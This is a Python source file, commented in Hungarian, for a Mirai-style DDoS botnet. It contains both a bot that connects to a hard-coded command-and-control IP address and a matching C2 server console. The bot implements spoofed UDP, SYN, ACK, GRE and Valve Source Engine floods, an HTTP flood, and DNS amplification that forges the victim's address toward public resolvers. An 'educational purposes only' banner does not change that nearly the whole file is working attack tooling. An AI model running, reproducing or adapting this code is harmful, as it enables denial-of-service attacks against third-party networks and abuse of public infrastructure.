#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
MIRAI STYLE DDoS BOT - 9375-ös port
Csak oktatási célokra!
"""

import socket
import struct
import random
import time
import threading
import os
import sys
import signal
import subprocess

# ----------------------------------------------------------------------------
# KONFIGURÁCIÓ - CNC 9375-ös port
# ----------------------------------------------------------------------------

CNC_HOST = "87.185.117.217"   # C2 szerver IP
CNC_PORT = 9375          # Mirai default port
BOT_ID = "bot_001"       # Bot azonosító

MAX_ATTACK_THREADS = 10
PACKET_SIZE = 1024

# ----------------------------------------------------------------------------
# XORShift VÉLETLENSZÁM GENERÁTOR (mint a C kódban)
# ----------------------------------------------------------------------------

rand_x = int(time.time())
rand_y = os.getpid() ^ os.getppid()
rand_z = int(time.time() * 1000000) % 0xFFFFFFFF
rand_w = rand_z ^ rand_y

def rand_next():
    """XORShift - ugyanaz mint a C-ben"""
    global rand_x, rand_y, rand_z, rand_w
    t = rand_x
    t ^= (t << 11) & 0xFFFFFFFF
    t ^= (t >> 8)
    rand_x = rand_y
    rand_y = rand_z
    rand_z = rand_w
    rand_w ^= (rand_w >> 19)
    rand_w ^= t
    return rand_w & 0xFFFFFFFF

def rand_range(min_val, max_val):
    return min_val + (rand_next() % (max_val - min_val + 1))

def rand_str(length):
    return bytes(rand_next() & 0xFF for _ in range(length))

def rand_alpha(length):
    alpha = b"abcdefghijklmnopqrstuvwxyz0123456789"
    return bytes(alpha[rand_next() % len(alpha)] for _ in range(length))

# ----------------------------------------------------------------------------
# CHECKSUM SZÁMÍTÁS (IP, TCP, UDP)
# ----------------------------------------------------------------------------

def checksum_generic(data):
    """IP checksum - ugyanaz mint a C-ben"""
    if len(data) % 2 == 1:
        data += b'\x00'
    
    sum_val = 0
    for i in range(0, len(data), 2):
        sum_val += struct.unpack('!H', data[i:i+2])[0]
        sum_val = (sum_val & 0xFFFF) + (sum_val >> 16)
    
    return ~sum_val & 0xFFFF

def checksum_tcpudp(ip_src, ip_dst, protocol, data, data_len):
    """TCP/UDP checksum pszeudo-fejléccel"""
    sum_val = 0
    
    # Pszeudo-fejléc
    sum_val += (ip_src >> 16) & 0xFFFF
    sum_val += ip_src & 0xFFFF
    sum_val += (ip_dst >> 16) & 0xFFFF
    sum_val += ip_dst & 0xFFFF
    sum_val += protocol
    sum_val += data_len
    
    if len(data) % 2 == 1:
        data += b'\x00'
    
    for i in range(0, len(data), 2):
        sum_val += struct.unpack('!H', data[i:i+2])[0]
        sum_val = (sum_val & 0xFFFF) + (sum_val >> 16)
    
    return ~sum_val & 0xFFFF

def build_ip_header(saddr, daddr, protocol, payload_len, ttl=64, tos=0, ident=None):
    """IP fejléc építése"""
    if ident is None:
        ident = rand_next() & 0xFFFF
    
    version_ihl = 0x45
    total_len = 20 + payload_len
    frag_off = 0x4000  # Don't fragment
    
    header = struct.pack(
        '!BBHHHBBHII',
        version_ihl, tos, total_len, ident, frag_off,
        ttl, protocol, 0, saddr, daddr
    )
    
    checksum = checksum_generic(header)
    header = header[:10] + struct.pack('!H', checksum) + header[12:]
    
    return header

# ----------------------------------------------------------------------------
# TÁMADÁSOK - MINDEN VEKTOR
# ----------------------------------------------------------------------------

class AttackMethods:
    """Támadási módszerek - minden vektor az eredeti Mirai-ból"""
    
    @staticmethod
    def udp_flood(target_ip, target_port, duration, packet_size=1024):
        """ATK_VEC_UDP - Egyszerű UDP flood"""
        end_time = time.time() + duration
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        except:
            return
        
        while time.time() < end_time:
            try:
                payload = rand_str(packet_size)
                sock.sendto(payload, (target_ip, target_port))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def udp_flood_raw(target_ip, target_port, duration, packet_size=1024):
        """ATK_VEC_UDP_PLAIN - Nyers UDP socket"""
        end_time = time.time() + duration
        target_addr = struct.unpack('!I', socket.inet_aton(target_ip))[0]
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            # Ha nincs root, visszaesés normál UDP-re
            AttackMethods.udp_flood(target_ip, target_port, duration, packet_size)
            return
        
        while time.time() < end_time:
            try:
                src_port = rand_range(1, 65535)
                dst_port = target_port if target_port > 0 else rand_range(1, 65535)
                src_ip = rand_next()
                
                # UDP fejléc
                udp_header = struct.pack('!HHHH', src_port, dst_port, 8 + packet_size, 0)
                payload = rand_str(packet_size)
                udp_data = udp_header + payload
                
                # IP fejléc
                ip_header = build_ip_header(src_ip, target_addr, socket.IPPROTO_UDP, 8 + packet_size)
                
                # UDP checksum
                udp_checksum = checksum_tcpudp(src_ip, target_addr, socket.IPPROTO_UDP, udp_data, 8 + packet_size)
                udp_header = udp_header[:6] + struct.pack('!H', udp_checksum) + udp_header[8:]
                
                packet = ip_header + udp_header + payload
                sock.sendto(packet, (target_ip, 0))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def tcp_syn_flood(target_ip, target_port, duration):
        """ATK_VEC_SYN - SYN flood TCP opciókkal"""
        end_time = time.time() + duration
        target_addr = struct.unpack('!I', socket.inet_aton(target_ip))[0]
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            return
        
        while time.time() < end_time:
            try:
                src_port = rand_range(1, 65535)
                dst_port = target_port if target_port > 0 else rand_range(1, 65535)
                src_ip = rand_next()
                seq_num = rand_next()
                
                # TCP opciók - MSS, SACK, Timestamp, Window Scale
                tcp_options = b'\x02\x04\x05\xb4'  # MSS 1460
                tcp_options += b'\x04\x02'          # SACK permitted
                tcp_options += b'\x08\x0a' + struct.pack('!II', rand_next(), 0)
                tcp_options += b'\x01'              # NOP
                tcp_options += b'\x03\x03\x06'      # Window scale
                
                tcp_header = struct.pack(
                    '!HHIIBBHHH',
                    src_port, dst_port,
                    seq_num, 0,
                    (5 + len(tcp_options) // 4) << 4,
                    0x02,  # SYN flag
                    rand_next() & 0xFFFF, 0, 0
                ) + tcp_options
                
                ip_header = build_ip_header(src_ip, target_addr, socket.IPPROTO_TCP, len(tcp_header))
                
                # TCP checksum
                tcp_checksum = checksum_tcpudp(src_ip, target_addr, socket.IPPROTO_TCP, tcp_header, len(tcp_header))
                tcp_header = tcp_header[:16] + struct.pack('!H', tcp_checksum) + tcp_header[18:]
                
                packet = ip_header + tcp_header
                sock.sendto(packet, (target_ip, 0))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def tcp_ack_flood(target_ip, target_port, duration):
        """ATK_VEC_ACK - ACK flood adattal"""
        end_time = time.time() + duration
        target_addr = struct.unpack('!I', socket.inet_aton(target_ip))[0]
        data_len = 512
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            return
        
        while time.time() < end_time:
            try:
                src_port = rand_range(1, 65535)
                dst_port = target_port if target_port > 0 else rand_range(1, 65535)
                src_ip = rand_next()
                seq_num = rand_next()
                ack_num = rand_next()
                
                tcp_header = struct.pack(
                    '!HHIIBBHHH',
                    src_port, dst_port,
                    seq_num, ack_num,
                    0x50,  # doff=5
                    0x10,  # ACK flag
                    rand_next() & 0xFFFF, 0, 0
                )
                
                payload = rand_str(data_len)
                tcp_data = tcp_header + payload
                
                ip_header = build_ip_header(src_ip, target_addr, socket.IPPROTO_TCP, len(tcp_data))
                
                tcp_checksum = checksum_tcpudp(src_ip, target_addr, socket.IPPROTO_TCP, tcp_data, len(tcp_data))
                tcp_data = tcp_data[:16] + struct.pack('!H', tcp_checksum) + tcp_data[18:]
                
                packet = ip_header + tcp_data
                sock.sendto(packet, (target_ip, 0))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def http_flood(target_ip, target_port, duration, path="/"):
        """ATK_VEC_HTTP - HTTP layer 7 flood"""
        end_time = time.time() + duration
        
        user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
            "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36",
            "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        ]
        
        headers = [
            f"GET {path} HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: {random.choice(user_agents)}\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\n\r\n",
            f"POST {path} HTTP/1.1\r\nHost: {target_ip}\r\nUser-Agent: {random.choice(user_agents)}\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 100\r\nConnection: keep-alive\r\n\r\n" + rand_str(100).decode('latin-1', errors='ignore'),
        ]
        
        sockets = []
        for _ in range(50):
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect((target_ip, target_port))
                s.setblocking(False)
                sockets.append(s)
            except:
                pass
        
        while time.time() < end_time:
            for s in sockets[:]:
                try:
                    req = random.choice(headers)
                    s.send(req.encode())
                except:
                    try:
                        sockets.remove(s)
                        s.close()
                    except:
                        pass
            
            while len(sockets) < 50 and time.time() < end_time:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    s.connect((target_ip, target_port))
                    s.setblocking(False)
                    sockets.append(s)
                except:
                    break
        
        for s in sockets:
            try:
                s.close()
            except:
                pass
    
    @staticmethod
    def dns_amplification(target_ip, duration, domain="example.com"):
        """ATK_VEC_DNS - DNS amplification"""
        end_time = time.time() + duration
        target_addr = struct.unpack('!I', socket.inet_aton(target_ip))[0]
        
        resolvers = [
            "8.8.8.8", "1.1.1.1", "208.67.222.222", 
            "9.9.9.9", "64.6.64.6", "4.2.2.2",
            "8.8.4.4", "1.0.0.1", "208.67.220.220"
        ]
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_UDP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            return
        
        while time.time() < end_time:
            try:
                resolver = random.choice(resolvers)
                resolver_addr = struct.unpack('!I', socket.inet_aton(resolver))[0]
                
                # DNS query
                dns_id = rand_next() & 0xFFFF
                dns_header = struct.pack('!HHHHHH', dns_id, 0x0100, 1, 0, 0, 0)
                
                # Domain kódolása
                qname = bytearray()
                for part in domain.split('.'):
                    qname.append(len(part))
                    qname.extend(part.encode())
                qname.append(0)
                
                question = struct.pack('!HH', 1, 1)  # TYPE A, CLASS IN
                dns_query = dns_header + qname + question
                
                # UDP fejléc
                src_port = rand_range(1, 65535)
                udp_header = struct.pack('!HHHH', src_port, 53, 8 + len(dns_query), 0)
                
                # IP fejléc - SPOOFOLT forrás (a cél IP-je)
                ip_header = build_ip_header(target_addr, resolver_addr, socket.IPPROTO_UDP, 8 + len(dns_query))
                
                # UDP checksum
                udp_data = udp_header + dns_query
                udp_checksum = checksum_tcpudp(target_addr, resolver_addr, socket.IPPROTO_UDP, udp_data, 8 + len(dns_query))
                udp_header = udp_header[:6] + struct.pack('!H', udp_checksum) + udp_header[8:]
                
                packet = ip_header + udp_header + dns_query
                sock.sendto(packet, (resolver, 0))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def gre_ip_flood(target_ip, duration):
        """ATK_VEC_GREIP - GRE IP flood"""
        end_time = time.time() + duration
        target_addr = struct.unpack('!I', socket.inet_aton(target_ip))[0]
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_GRE)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        except:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            except:
                return
        
        while time.time() < end_time:
            try:
                src_ip = rand_next()
                
                # GRE fejléc
                gre_header = struct.pack('!HH', 0, 0x0800)  # Protocol = IP
                
                # Encapsulated IP (UDP payload)
                inner_payload = rand_str(64)
                inner_udp = struct.pack('!HHHH', rand_range(1, 65535), rand_range(1, 65535), 8 + 64, 0)
                inner_ip = build_ip_header(src_ip, target_addr, socket.IPPROTO_UDP, 8 + 64) + inner_udp + inner_payload
                
                # Külső IP
                outer_ip = build_ip_header(rand_next(), target_addr, socket.IPPROTO_GRE, len(gre_header) + len(inner_ip))
                
                packet = outer_ip + gre_header + inner_ip
                sock.sendto(packet, (target_ip, 0))
            except:
                pass
        
        sock.close()
    
    @staticmethod
    def vse_flood(target_ip, target_port, duration):
        """ATK_VEC_VSE - Valve Source Engine flood"""
        end_time = time.time() + duration
        
        # VSE query payload
        vse_payload = b'\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00'
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        except:
            return
        
        while time.time() < end_time:
            try:
                sock.sendto(vse_payload, (target_ip, target_port if target_port > 0 else 27015))
            except:
                pass
        
        sock.close()

# ----------------------------------------------------------------------------
# PROTOKOLL PARSER - MINT AZ EREDETI MIRAI-BAN
# ----------------------------------------------------------------------------

def parse_attack_command(data):
    """
    Parancs feldolgozása - ugyanaz a formátum mint a C-ben:
    [duration:4][vector:1][targs_len:1][targets...][opts_len:1][options...]
    """
    if len(data) < 8:
        return None
    
    offset = 0
    
    # Duration (4 bytes, big-endian)
    duration = struct.unpack('!I', data[offset:offset+4])[0]
    offset += 4
    
    # Vector (1 byte)
    vector = data[offset]
    offset += 1
    
    # Target count (1 byte)
    targs_len = data[offset]
    offset += 1
    
    if targs_len == 0:
        return None
    
    # Targets
    targets = []
    for _ in range(targs_len):
        if offset + 4 > len(data):
            return None
        addr = struct.unpack('!I', data[offset:offset+4])[0]
        offset += 4
        if offset >= len(data):
            return None
        netmask = data[offset]
        offset += 1
        targets.append((addr, netmask))
    
    # Options count
    if offset >= len(data):
        return None
    opts_len = data[offset]
    offset += 1
    
    options = {}
    for _ in range(opts_len):
        if offset + 1 >= len(data):
            break
        key = data[offset]
        offset += 1
        if offset >= len(data):
            break
        val_len = data[offset]
        offset += 1
        if offset + val_len > len(data):
            break
        val = data[offset:offset+val_len]
        offset += val_len
        options[key] = val
    
    return {
        'duration': duration,
        'vector': vector,
        'targets': targets,
        'options': options
    }

# ----------------------------------------------------------------------------
# BOT OSZTÁLY - 9375-ÖS PORT
# ----------------------------------------------------------------------------

class MiraiBot:
    """Mirai stílusú bot - 9375-ös port"""
    
    def __init__(self, cnc_host=CNC_HOST, cnc_port=CNC_PORT, bot_id=BOT_ID):
        self.cnc_host = cnc_host
        self.cnc_port = cnc_port
        self.bot_id = bot_id
        self.running = True
        self.sock = None
        self.connected = False
        self.attack_threads = []
        self.attack_ongoing = [0] * 3  # MAX 3 concurrent attack
        
        print(f"[+] Bot inicializálva: {self.bot_id}")
        print(f"[+] CNC: {self.cnc_host}:{self.cnc_port}")
    
    def connect(self):
        """Csatlakozás a CNC-hez (9375-ös port)"""
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(5)
            self.sock.connect((self.cnc_host, self.cnc_port))
            self.connected = True
            
            # Azonosítás - ugyanaz mint a C-ben
            # 4 byte: 0x00000001
            # 1 byte: id hossz
            # id string
            self.sock.send(struct.pack('!I', 1))
            id_len = len(self.bot_id)
            self.sock.send(struct.pack('!B', id_len))
            if id_len > 0:
                self.sock.send(self.bot_id.encode())
            
            print(f"[+] Csatlakozva a CNC-hez: {self.cnc_host}:{self.cnc_port}")
            return True
        except Exception as e:
            print(f"[-] Nem sikerült csatlakozni: {e}")
            return False
    
    def recv_packet(self):
        """Csomag fogadása - ugyanaz a protokoll mint a C-ben"""
        try:
            # Hossz fogadása (2 bytes, big-endian)
            len_data = self.sock.recv(2)
            if not len_data or len(len_data) < 2:
                return None
            
            packet_len = struct.unpack('!H', len_data)[0]
            if packet_len == 0:
                return None
            if packet_len > 1024 * 1024:  # Max 1MB
                return None
            
            # Adat fogadása
            data = b''
            while len(data) < packet_len:
                chunk = self.sock.recv(packet_len - len(data))
                if not chunk:
                    return None
                data += chunk
            
            return data
        except:
            return None
    
    def send_keepalive(self):
        """Keepalive küldése - 0 hosszú csomag"""
        try:
            self.sock.send(struct.pack('!H', 0))
            return True
        except:
            return False
    
    def start_attack(self, vector, targets, duration, options):
        """Támadás indítása"""
        attack_map = {
            0: ('udp', AttackMethods.udp_flood),
            1: ('vse', AttackMethods.vse_flood),
            2: ('dns', AttackMethods.dns_amplification),
            3: ('syn', AttackMethods.tcp_syn_flood),
            4: ('ack', AttackMethods.tcp_ack_flood),
            9: ('udp_raw', AttackMethods.udp_flood_raw),
            10: ('http', AttackMethods.http_flood),
            6: ('gre', AttackMethods.gre_ip_flood),
        }
        
        attack_info = attack_map.get(vector)
        if not attack_info:
            print(f"[-] Ismeretlen vektor: {vector}")
            return False
        
        attack_name, attack_func = attack_info
        
        # Opciók kinyerése
        port = 80
        if 7 in options:  # ATK_OPT_DPORT
            port = struct.unpack('!H', options[7][:2])[0] if len(options[7]) >= 2 else 80
        
        path = "/"
        if 22 in options:  # ATK_OPT_PATH
            path = options[22].decode('utf-8', errors='ignore')
        
        domain = "example.com"
        if 8 in options:  # ATK_OPT_DOMAIN
            domain = options[8].decode('utf-8', errors='ignore')
        
        packet_size = 1024
        if 0 in options:  # ATK_OPT_PAYLOAD_SIZE
            packet_size = struct.unpack('!H', options[0][:2])[0] if len(options[0]) >= 2 else 1024
        
        # Célok feldolgozása
        target_ips = []
        for addr, netmask in targets:
            if netmask < 32:
                # Prefix támadás
                mask = (1 << (32 - netmask)) - 1
                for _ in range(10):  # 10 random IP a tartományból
                    ip = addr + (rand_next() & mask)
                    target_ips.append(socket.inet_ntoa(struct.pack('!I', ip)))
            else:
                target_ips.append(socket.inet_ntoa(struct.pack('!I', addr)))
        
        print(f"[+] Támadás indítva: {attack_name}")
        print(f"    Célok: {len(target_ips)} IP")
        print(f"    Port: {port}")
        print(f"    Időtartam: {duration}s")
        
        # Támadás indítása minden célra (max 3 párhuzamos)
        for ip in target_ips[:3]:  # Max 3 concurrent
            thread = threading.Thread(
                target=self._run_attack,
                args=(attack_func, ip, port, duration, path, domain, packet_size)
            )
            thread.daemon = True
            thread.start()
            self.attack_threads.append(thread)
        
        return True
    
    def _run_attack(self, attack_func, target_ip, port, duration, path, domain, packet_size):
        """Támadás futtatása egy cél ellen"""
        try:
            if attack_func == AttackMethods.udp_flood:
                attack_func(target_ip, port, duration, packet_size)
            elif attack_func == AttackMethods.udp_flood_raw:
                attack_func(target_ip, port, duration, packet_size)
            elif attack_func == AttackMethods.http_flood:
                attack_func(target_ip, port, duration, path)
            elif attack_func == AttackMethods.dns_amplification:
                attack_func(target_ip, duration, domain)
            elif attack_func == AttackMethods.vse_flood:
                attack_func(target_ip, port, duration)
            else:
                attack_func(target_ip, port, duration)
        except Exception as e:
            print(f"[-] Támadás hiba: {e}")
    
    def stop_attacks(self):
        """Minden támadás leállítása"""
        # A szálak daemon-ok, így nem kell kill-elni
        self.attack_threads = []
        print("[+] Minden támadás leállítva")
    
    def handle_command(self, data):
        """Parancs feldolgozása - ugyanaz a formátum mint a C-ben"""
        cmd = parse_attack_command(data)
        if not cmd:
            return
        
        print(f"[+] Parancs fogadva: duration={cmd['duration']}s vector={cmd['vector']}")
        
        self.start_attack(
            cmd['vector'],
            cmd['targets'],
            cmd['duration'],
            cmd['options']
        )
    
    def run(self):
        """Fő ciklus"""
        ping_counter = 0
        
        while self.running:
            if not self.connected:
                if not self.connect():
                    time.sleep(5)
                    continue
            
            try:
                # Adat fogadása
                data = self.recv_packet()
                
                if data is None:
                    # Keepalive küldése (mint a C-ben)
                    ping_counter += 1
                    if ping_counter % 6 == 0:
                        self.send_keepalive()
                    time.sleep(0.1)
                    continue
                
                # Parancs feldolgozása
                self.handle_command(data)
                
            except Exception as e:
                print(f"[-] Hiba: {e}")
                self.connected = False
                if self.sock:
                    try:
                        self.sock.close()
                    except:
                        pass
                    self.sock = None
                time.sleep(1)
    
    def stop(self):
        """Bot leállítása"""
        self.running = False
        self.stop_attacks()
        if self.sock:
            try:
                self.sock.close()
            except:
                pass

# ----------------------------------------------------------------------------
# EGYSZERŰ CNC SZERVER A 9375-ÖS PORTHOZ
# ----------------------------------------------------------------------------

class SimpleCNCServer:
    """Egyszerű CNC szerver a 9375-ös porton"""
    
    def __init__(self, host='0.0.0.0', port=9375):
        self.host = host
        self.port = port
        self.running = True
        self.bots = []
    
    def start(self):
        """Szerver indítása"""
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((self.host, self.port))
        server.listen(100)
        
        print(f"[*] CNC szerver fut: {self.host}:{self.port}")
        print("[*] Parancsok (Mirai formátumban):")
        print("    attack <vector> <target> <port> <duration>")
        print("    vectors: udp, syn, ack, http, dns, vse, gre")
        print("    list - BOT-ok listázása")
        print("    stop - Támadások leállítása")
        print("    kill - Botok leállítása")
        print("    exit - Kilépés")
        
        while self.running:
            try:
                server.settimeout(1)
                conn, addr = server.accept()
                print(f"[+] Bot csatlakozott: {addr}")
                self.bots.append(conn)
                
                # Bot fogadása külön szálban
                thread = threading.Thread(
                    target=self._handle_bot,
                    args=(conn, addr)
                )
                thread.daemon = True
                thread.start()
                
            except socket.timeout:
                # Parancsok kezelése
                if sys.stdin in select.select([sys.stdin], [], [], 0)[0]:
                    cmd = sys.stdin.readline().strip()
                    self._handle_command(cmd)
                continue
            except:
                break
        
        server.close()
    
    def _handle_bot(self, conn, addr):
        """Bot kapcsolat kezelése"""
        try:
            while True:
                # Keepalive fogadása
                data = conn.recv(2)
                if not data:
                    break
                
                # Ha 0 hosszú, az keepalive
                if len(data) == 2:
                    pkt_len = struct.unpack('!H', data)[0]
                    if pkt_len == 0:
                        continue
                    
                    # Adat fogadása
                    cmd_data = b''
                    while len(cmd_data) < pkt_len:
                        chunk = conn.recv(pkt_len - len(cmd_data))
                        if not chunk:
                            break
                        cmd_data += chunk
                    
                    if cmd_data:
                        print(f"[{addr}] Támadási parancs fogadva: {len(cmd_data)} bytes")
                
        except:
            pass
        
        if conn in self.bots:
            self.bots.remove(conn)
        conn.close()
        print(f"[-] Bot lecsatlakozott: {addr}")
    
    def _handle_command(self, cmd):
        """Parancsok kezelése"""
        if not cmd:
            return
        
        parts = cmd.split()
        cmd_type = parts[0].lower()
        
        if cmd_type == 'list':
            print(f"[*] Csatlakozott botok: {len(self.bots)}")
        
        elif cmd_type == 'attack' and len(parts) >= 5:
            method = parts[1]
            target = parts[2]
            port = int(parts[3])
            duration = int(parts[4])
            
            # Vektor kódolás
            vector_map = {
                'udp': 0, 'vse': 1, 'dns': 2, 'syn': 3,
                'ack': 4, 'gre': 6, 'udp_raw': 9, 'http': 10
            }
            vector = vector_map.get(method, 0)
            
            # Parancs csomag építése
            target_addr = struct.unpack('!I', socket.inet_aton(target))[0]
            
            # [duration:4][vector:1][targs_len:1][targets...]
            packet = struct.pack('!I', duration)  # duration
            packet += struct.pack('!B', vector)   # vector
            packet += struct.pack('!B', 1)        # targs_len
            packet += struct.pack('!I', target_addr)  # addr
            packet += struct.pack('!B', 32)       # netmask
            
            # Options: dport
            packet += struct.pack('!B', 1)        # opts_len
            packet += struct.pack('!B', 7)        # ATK_OPT_DPORT
            packet += struct.pack('!B', 2)        # val_len
            packet += struct.pack('!H', port)     # port
            
            # Csomag küldése minden botnak
            pkt_len = len(packet)
            for bot in self.bots:
                try:
                    bot.send(struct.pack('!H', pkt_len))
                    bot.send(packet)
                except:
                    pass
            
            print(f"[*] Támadás indítva: {method} {target}:{port} - {duration}s")
        
        elif cmd_type == 'stop':
            # STOP parancs küldése
            for bot in self.bots:
                try:
                    bot.send(struct.pack('!H', 0))
                except:
                    pass
            print("[*] Támadások leállítva")
        
        elif cmd_type == 'kill':
            for bot in self.bots:
                try:
                    bot.close()
                except:
                    pass
            self.bots = []
            print("[*] Minden bot leállítva")
        
        elif cmd_type == 'exit':
            self.running = False
    
    def stop(self):
        self.running = False

# ----------------------------------------------------------------------------
# INDÍTÁS
# ----------------------------------------------------------------------------

def main():
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║  ██████╗  ██████╗ ████████╗                            ║
    ║  ██╔══██╗██╔═══██╗╚══██╔══╝   MIRAI STYLE BOT        ║
    ║  ██████╔╝██║   ██║   ██║     9375-ös PORT            ║
    ║  ██╔══██╗██║   ██║   ██║                              ║
    ║  ██████╔╝╚██████╔╝   ██║   CSAK OKTATÁSI CÉLRA!      ║
    ║  ╚═════╝  ╚═════╝    ╚═╝                              ║
    ╚══════════════════════════════════════════════════════════╝
    """)
    
    mode = 'bot'
    cnc_host = CNC_HOST
    cnc_port = CNC_PORT
    
    if len(sys.argv) > 1:
        if sys.argv[1] == 'server':
            mode = 'server'
            if len(sys.argv) > 2:
                cnc_port = int(sys.argv[2])
        elif sys.argv[1] == 'bot':
            if len(sys.argv) > 2:
                cnc_host = sys.argv[2]
            if len(sys.argv) > 3:
                cnc_port = int(sys.argv[3])
    
    if mode == 'server':
        server = SimpleCNCServer(host='0.0.0.0', port=cnc_port)
        try:
            server.start()
        except KeyboardInterrupt:
            print("\n[*] Szerver leállítva")
            server.stop()
    else:
        bot = MiraiBot(cnc_host=cnc_host, cnc_port=cnc_port, bot_id=f"bot_{rand_next() & 0xFFFF:04x}")
        
        def signal_handler(sig, frame):
            print("\n[*] Bot leállítása...")
            bot.stop()
            sys.exit(0)
        
        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)
        
        try:
            bot.run()
        except KeyboardInterrupt:
            bot.stop()
            print("\n[*] Bot leállítva")

if __name__ == "__main__":
    main()